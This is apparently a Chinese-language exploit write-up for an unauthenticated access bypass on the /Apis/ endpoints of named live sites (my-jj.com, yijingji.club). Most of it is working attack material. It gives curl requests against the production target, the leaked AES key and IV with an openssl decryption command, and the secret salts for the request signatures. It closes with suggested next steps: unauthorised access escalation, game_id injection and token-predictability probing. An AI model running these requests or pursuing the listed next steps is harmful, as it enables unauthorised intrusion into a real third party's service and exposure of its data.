# ============================================================
# yijingji / my-jj.com 系 /Apis/* Key 门按控制器白名单绕过
# 目标：https://my-jj.com/Apis/PgGame/getGameList（同族 yijingji.club 同套系统）
# 性质：未授权访问（无需 Cookie / WAPWEBSIT / auth_key / 加密体）
# ============================================================

# ---------- 1. 裸 GET 探点（无任何头、无 body） ----------
curl -sk -D- "https://my-jj.com/Apis/PgGame/getGameList" | head -c 300
# 期望：
#   HTTP/2 200
#   content-type: text/html; charset=UTF-8
#   set-cookie: PHPSESSID=...; path=/; secure; HttpOnly
#   <body 为 base64(AES-256-CBC) 密文，原始约 7768 字节>

# ---------- 2. 解密响应（全站响应同密钥） ----------
# key = e4f2a8b9c7d5e3f1a6b8c9d4e2f5a7b8   (AES-256-CBC, 32B)
# iv  = a7f3e9d2b8c4f1e6                     (16B)
# 注：本条目对应目标与 yijingji-apis 签名协议条目(前端 api-DrOfxQKM.js)为同族不同部署，
#     两套 key/iv 均取自各自前端产物，请以目标前端实际解出的为准。
curl -sk "https://my-jj.com/Apis/PgGame/getGameList" \
 | openssl enc -d -aes-256-cbc -a -A \
     -K e4f2a8b9c7d5e3f1a6b8c9d4e2f5a7b8 \
     -iv a7f3e9d2b8c4f1e6

# 命中判据（解出明文）：
# {"status":1,"message":"ok","data":[
#   {"game_id":65,"name":"麻將胡了","name_en":"Mahjong Ways",
#    "url":"http://my-jj.com/Apis/PgGame/indexV1?game_id=65&token=<REDACTED>",
#    "icon":"https://res.static1jj.com/Public/image/pgslot/65.png"}, ... 共 24 条 ]}

# ---------- 3. 阴性对照：证明是白名单绕过而非 Key 门失效 ----------
# 带合法签名的其它 action 仍被拦（WAPWEBSIT=md5("YJJ_value2"+t), auth_key=md5(md5(sorted_query)+"YJJ_Ab22--"), AES 加密合法 body）
# 参考 yijingji-apis 签名协议条目生成
POST /Apis/Index/getCountryPrefix HTTP/2
Host: my-jj.com
Content-Type: application/x-www-form-urlencoded
WAPWEBSIT: <md5("YJJ_value2"+timestamp)>
auth_key: <md5(md5(sorted_query)+"YJJ_Ab22--")>

<AES 加密的合法请求体>
# 期望仍返回：{"status":0,"message":"Key不能为空","code":1004,"show_error":1}
# => 同一时段、同批接口 /Apis/Index/*、/Apis/User/*、/Apis/Deposit/*、/Apis/Active/* 均 1004
# => 说明服务端按「控制器/动作」白名单跳过 Key 门

# ---------- 4. 同族白名单动作：/Apis/Game/start ----------
# 固定返回外部跳转 URL（如 https://m.iadjzbl.xyz?lang=1），同样无需签名
curl -sk "https://my-jj.com/Apis/Game/start"

# ---------- 5. 后续利用方向（本次未深入） ----------
# a) getGameList 解出的 url 内含 token，24 条共用同一 token，传任意 token 也不校验
#    -> 打 /Apis/PgGame/indexV1?game_id=X&token=Y：试越权、game_id 注入、token 可预测性
# b) 找 PgGame 控制器其它 public 动作，批量裸 GET 做同名同批的绕过探测

# ---------- 观测事实 ----------
# - 24 款游戏目录 / 7768 字节密文
# - token 每请求随机；服务端不校验传入 token
# - 泄露面有限（公开游戏目录），故定级 low；价值在于定位到唯一可达真实业务控制器 PgGame